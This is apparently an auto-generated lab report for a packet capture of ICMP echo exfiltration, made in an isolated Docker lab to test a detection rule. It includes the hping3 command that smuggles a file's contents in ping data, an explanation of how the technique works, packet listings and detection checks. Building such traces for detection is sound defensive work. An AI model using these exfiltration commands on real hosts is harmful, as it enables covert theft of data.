# attack.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:52:07Z; regenerate with: cyberlab doc <lab> attack.pcap -->

-1 -E file -d 64: 30 echo requests carrying the file; rule 341: echo data not a standard ping fill, first per pair in 10 s; fires.

| | |
|---|---|
| Mission | file exfiltration in ICMP echo data with hping3, plus ordinary pings as benign |
| Standards | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| Lab | `mmt-g2-341-icmp-exfil` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:52:06Z |
| Frames | 60 (ether, pcap) |
| Duration | 5.802927 seconds (first packet 2026-12-05 20:51:46.562790 UTC) |
| Size | 7344 bytes |
| SHA-256 | `07701e53fe4ee2d6e3b94a54eceb9bc3161ae4ef651dae26e1853d0a35ed4304` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.28.0.2`** (lab service `generator`, built from `generator-image/`) attacks **Victim `172.28.0.1`** (lab service `victim`, `debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.28.0.2<br/>service generator<br/>built from generator-image/"]
    n1["Victim<br/>172.28.0.1<br/>service victim<br/>debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e"]
  end
  n0 -- "30 frames" --> n1
  n1 -- "30 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.28.0.2` | `6e:58:94:28:ba:d0` | `generator` (built from `generator-image/`) | 30 | 30 | Docker, while the lab ran |
| Victim | `172.28.0.1` | `ba:61:ce:75:2d:85` | `victim` (`debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e`) | 30 | 30 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) | Exfiltration Over Unencrypted Non-C2 Protocol (attack.mitre.org, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** hping3 man page and datafiller.c: -E file fills the data of each packet from the file → hping3 -1 -E file -d 64

## What it contains

- **Protocol:** ICMP echo (IPv4)
- **Made for:** mmt-rule-generator (issue #91 batch 2, writer mmt-G2): test_rule.sh --attack/--benign for rule 341
- **Mission scope:** ICMP echo exfiltration (hping3) against a Linux host, for an mmt-security rule
- **Requested:** 2026-12-05: issue #91 batch 2 → attack.pcap, attack-xfill.pcap, benign.pcap

### Exchange

30 of 60 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.28.0.2
  participant p1 as Victim<br/>172.28.0.1
  p0->>p1: [1] 0.000 s ICMP Echo (ping) request  id=0x0900, seq=0/0, ttl=64
  p1-->>p0: [2] 0.000 s ICMP Echo (ping) reply    id=0x0900, seq=0/0, ttl=64 (req…
  p0->>p1: [3] 0.200 s ICMP Echo (ping) request  id=0x0900, seq=256/1, ttl=64
  p1-->>p0: [4] 0.200 s ICMP Echo (ping) reply    id=0x0900, seq=256/1, ttl=64 (r…
  p0->>p1: [5] 0.400 s ICMP Echo (ping) request  id=0x0900, seq=512/2, ttl=64
  p1-->>p0: [6] 0.400 s ICMP Echo (ping) reply    id=0x0900, seq=512/2, ttl=64 (r…
  p0->>p1: [7] 0.600 s ICMP Echo (ping) request  id=0x0900, seq=768/3, ttl=64
  p1-->>p0: [8] 0.600 s ICMP Echo (ping) reply    id=0x0900, seq=768/3, ttl=64 (r…
  p0->>p1: [9] 0.800 s ICMP Echo (ping) request  id=0x0900, seq=1024/4, ttl=64
  p1-->>p0: [10] 0.800 s ICMP Echo (ping) reply    id=0x0900, seq=1024/4, ttl=64 …
  p0->>p1: [11] 1.001 s ICMP Echo (ping) request  id=0x0900, seq=1280/5, ttl=64
  p1-->>p0: [12] 1.001 s ICMP Echo (ping) reply    id=0x0900, seq=1280/5, ttl=64 …
  p0->>p1: [13] 1.201 s ICMP Echo (ping) request  id=0x0900, seq=1536/6, ttl=64
  p1-->>p0: [14] 1.201 s ICMP Echo (ping) reply    id=0x0900, seq=1536/6, ttl=64 …
  p0->>p1: [15] 1.401 s ICMP Echo (ping) request  id=0x0900, seq=1792/7, ttl=64
  p1-->>p0: [16] 1.401 s ICMP Echo (ping) reply    id=0x0900, seq=1792/7, ttl=64 …
  p0->>p1: [17] 1.601 s ICMP Echo (ping) request  id=0x0900, seq=2048/8, ttl=64
  p1-->>p0: [18] 1.601 s ICMP Echo (ping) reply    id=0x0900, seq=2048/8, ttl=64 …
  p0->>p1: [19] 1.801 s ICMP Echo (ping) request  id=0x0900, seq=2304/9, ttl=64
  p1-->>p0: [20] 1.801 s ICMP Echo (ping) reply    id=0x0900, seq=2304/9, ttl=64 …
  p0->>p1: [21] 2.001 s ICMP Echo (ping) request  id=0x0900, seq=2560/10, ttl=64
  p1-->>p0: [22] 2.001 s ICMP Echo (ping) reply    id=0x0900, seq=2560/10, ttl=64…
  p0->>p1: [23] 2.201 s ICMP Echo (ping) request  id=0x0900, seq=2816/11, ttl=64
  p1-->>p0: [24] 2.201 s ICMP Echo (ping) reply    id=0x0900, seq=2816/11, ttl=64…
  p0->>p1: [25] 2.401 s ICMP Echo (ping) request  id=0x0900, seq=3072/12, ttl=64
  p1-->>p0: [26] 2.401 s ICMP Echo (ping) reply    id=0x0900, seq=3072/12, ttl=64…
  p0->>p1: [27] 2.601 s ICMP Echo (ping) request  id=0x0900, seq=3328/13, ttl=64
  p1-->>p0: [28] 2.601 s ICMP Echo (ping) reply    id=0x0900, seq=3328/13, ttl=64…
  p0->>p1: [29] 2.801 s ICMP Echo (ping) request  id=0x0900, seq=3584/14, ttl=64
  p1-->>p0: [30] 2.801 s ICMP Echo (ping) reply    id=0x0900, seq=3584/14, ttl=64…
  Note over p0,p1: 30 more frame(s) not drawn
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 0.2 s, all directions"
  x-axis "seconds since the first frame" ["0", "0.2", "0.4", "0.6", "0.8", "1", "1.2", "1.4", "1.6", "1.8", "2", "2.2", "2.4", "2.6", "2.8", "3", "3.2", "3.4", "3.6", "3.8", "4", "4.2", "4.4", "4.6", "4.8", "5", "5.2", "5.4", "5.6", "5.8"]
  y-axis "frames"
  bar [2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "ICMP" : 60
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:60 bytes:6360
  ip                                     frames:60 bytes:6360
    icmp                                 frames:60 bytes:6360
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.28.0.2           <-> 172.28.0.1                30 3180 bytes      30 3180 bytes      60 6360 bytes     0.000000000         5.8029
```

Packets (first 40 of 60) (`tshark -n -r attack.pcap`):

```text
    1   0.000000   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=0/0, ttl=64
    2   0.000012   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=0/0, ttl=64 (request in 1)
    3   0.200109   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=256/1, ttl=64
    4   0.200138   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=256/1, ttl=64 (request in 3)
    5   0.400219   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=512/2, ttl=64
    6   0.400249   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=512/2, ttl=64 (request in 5)
    7   0.600332   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=768/3, ttl=64
    8   0.600357   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=768/3, ttl=64 (request in 7)
    9   0.800439   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=1024/4, ttl=64
   10   0.800466   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=1024/4, ttl=64 (request in 9)
   11   1.000554   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=1280/5, ttl=64
   12   1.000583   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=1280/5, ttl=64 (request in 11)
   13   1.200673   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=1536/6, ttl=64
   14   1.200704   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=1536/6, ttl=64 (request in 13)
   15   1.400813   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=1792/7, ttl=64
   16   1.400846   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=1792/7, ttl=64 (request in 15)
   17   1.600925   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=2048/8, ttl=64
   18   1.600942   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=2048/8, ttl=64 (request in 17)
   19   1.801024   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=2304/9, ttl=64
   20   1.801054   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=2304/9, ttl=64 (request in 19)
   21   2.001121   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=2560/10, ttl=64
   22   2.001138   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=2560/10, ttl=64 (request in 21)
   23   2.201198   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=2816/11, ttl=64
   24   2.201218   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=2816/11, ttl=64 (request in 23)
   25   2.401305   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=3072/12, ttl=64
   26   2.401332   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=3072/12, ttl=64 (request in 25)
   27   2.601404   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=3328/13, ttl=64
   28   2.601425   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=3328/13, ttl=64 (request in 27)
   29   2.801480   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=3584/14, ttl=64
   30   2.801496   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=3584/14, ttl=64 (request in 29)
   31   3.001549   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=3840/15, ttl=64
   32   3.001569   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=3840/15, ttl=64 (request in 31)
   33   3.201632   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=4096/16, ttl=64
   34   3.201654   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=4096/16, ttl=64 (request in 33)
   35   3.401711   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=4352/17, ttl=64
   36   3.401730   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=4352/17, ttl=64 (request in 35)
   37   3.601789   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=4608/18, ttl=64
   38   3.601808   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=4608/18, ttl=64 (request in 37)
   39   3.801871   172.28.0.2 → 172.28.0.1   ICMP 106 Echo (ping) request  id=0x0900, seq=4864/19, ttl=64
   40   3.801891   172.28.0.1 → 172.28.0.2   ICMP 106 Echo (ping) reply    id=0x0900, seq=4864/19, ttl=64 (request in 39)
… 20 more
```

</details>

## Mechanism: ICMP echo exfiltration with hping3 (T1048.003)

**Who is who:** the exfiltrating host is the lab's `generator` service (hping3); the receiving host is the `victim` service (a Debian host whose kernel answers echo requests). Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant A as Compromised host (hping3)
  participant R as Receiver
  loop each 64-byte chunk of the file
    A->>R: ICMP echo request, data = next 64 bytes of the file
    R-->>A: echo reply (same data)
  end
```

hping3 in ICMP mode (-1) with -E <file> and -d <size> reads the next <size> bytes of the file into the data of each echo request (datafiller.c), so the file crosses the network in ping packets. Standard ping tools fill the data with a fixed pattern: iputils writes byte i at offset i after the timestamp (ping_common.c), BusyBox writes one pattern byte (default 0, ping.c), Windows sends "abcdefghijklmnopqrstuvwabcdefghi". A detector keys on echo data that matches none of those fills.

### In this trace

```mermaid
sequenceDiagram
  participant A as generator (hping3 -1 -E loot.txt -d 64)
  participant R as victim
  A->>R: 30 echo requests with file data
```

### References

- [T1048.003](https://attack.mitre.org/techniques/T1048/003/)
- [hping datafiller.c](https://github.com/antirez/hping/blob/master/datafiller.c)
- [iputils ping_common.c](https://github.com/iputils/iputils/blob/master/ping/ping_common.c)
- [BusyBox ping.c](https://github.com/mirror/busybox/blob/master/networking/ping.c)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "icmp.type == 8 && data.len == 64", "min": 25, "claim": "hping3 -1 -d 64: 64-byte echo data read from the file"},
  {"filter": "icmp.type == 8 && data.data contains \"db_password\"", "min": 1, "claim": "file content in the echo data"},
  {"filter": "icmp", "min": 1, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 60 frames (1..10000)
- PASS 'icmp.type == 8 && data.len == 64' matches 30 frame(s), expected 25..∞ [claim: hping3 -1 -d 64: 64-byte echo data read from the file]
- PASS 'icmp.type == 8 && data.data contains "db_password"' matches 2 frame(s), expected 1..∞ [claim: file content in the echo data]
- PASS 'icmp' matches 60 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode attack"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/attack.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 5 checks, PASS"]
  s6["out/attack.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — real hping3 and real ping implementations (the Windows pattern is sent with scapy, labelled)
- **Server/client:** hping3 3.a2.ds2, iputils-ping 20221126, BusyBox 1.35, python3-scapy 2.5 (Debian 12) on debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e
- **Command:** `cyberlab run <lab> attack`
- **Environment:** `MODE=attack`, `PCAP=attack`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/attack.pcap icmp` (network of `service:victim`) |
| generator | built from `generator-image/Dockerfile` | `sh /lab/gen.sh victim attack` |
| victim | `debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | `sleep 600` |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab-mmt-g2-341-icmp-exfil-generator:latest` | `sha256:0008326b0c22` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `debian:12-slim` | `sha256:c59f6dfd2656` | `debian@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | linux/arm64/v8 |
| base `debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | `sha256:c59f6dfd2656` | `debian@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | linux/arm64/v8 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `75dc7711438e7896…` | same |
| [`gen.sh`](../gen.sh) | `fef74e95e4f2aa59…` | same |
| [`generator-image/Dockerfile`](../generator-image/Dockerfile) | `ea649874daf12baf…` | same |
| [`generator-image/winping.py`](../generator-image/winping.py) | `6a0b24095c14f801…` | same |

Generator output (last 15 lines of [`attack.generator.log`](attack.generator.log)):

```text
len=92 ip=172.28.0.1 ttl=64 id=2346 icmp_seq=15 rtt=0.2 ms
len=92 ip=172.28.0.1 ttl=64 id=2435 icmp_seq=16 rtt=0.2 ms
len=92 ip=172.28.0.1 ttl=64 id=2590 icmp_seq=17 rtt=0.1 ms
len=92 ip=172.28.0.1 ttl=64 id=2647 icmp_seq=18 rtt=2.0 ms
len=92 ip=172.28.0.1 ttl=64 id=2846 icmp_seq=19 rtt=1.9 ms
len=92 ip=172.28.0.1 ttl=64 id=2869 icmp_seq=20 rtt=1.8 ms
len=92 ip=172.28.0.1 ttl=64 id=2980 icmp_seq=21 rtt=1.7 ms
len=92 ip=172.28.0.1 ttl=64 id=2990 icmp_seq=22 rtt=1.6 ms
len=92 ip=172.28.0.1 ttl=64 id=3116 icmp_seq=23 rtt=1.5 ms
len=92 ip=172.28.0.1 ttl=64 id=3278 icmp_seq=24 rtt=1.4 ms
len=92 ip=172.28.0.1 ttl=64 id=3328 icmp_seq=25 rtt=1.3 ms
len=92 ip=172.28.0.1 ttl=64 id=3353 icmp_seq=26 rtt=1.2 ms
len=92 ip=172.28.0.1 ttl=64 id=3371 icmp_seq=27 rtt=1.1 ms
len=92 ip=172.28.0.1 ttl=64 id=3520 icmp_seq=28 rtt=1.0 ms
len=92 ip=172.28.0.1 ttl=64 id=3655 icmp_seq=29 rtt=0.9 ms
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`mmt-g2-341-icmp-exfil`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> attack` with the copy as `<lab-dir>`. It regenerates `out/attack.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
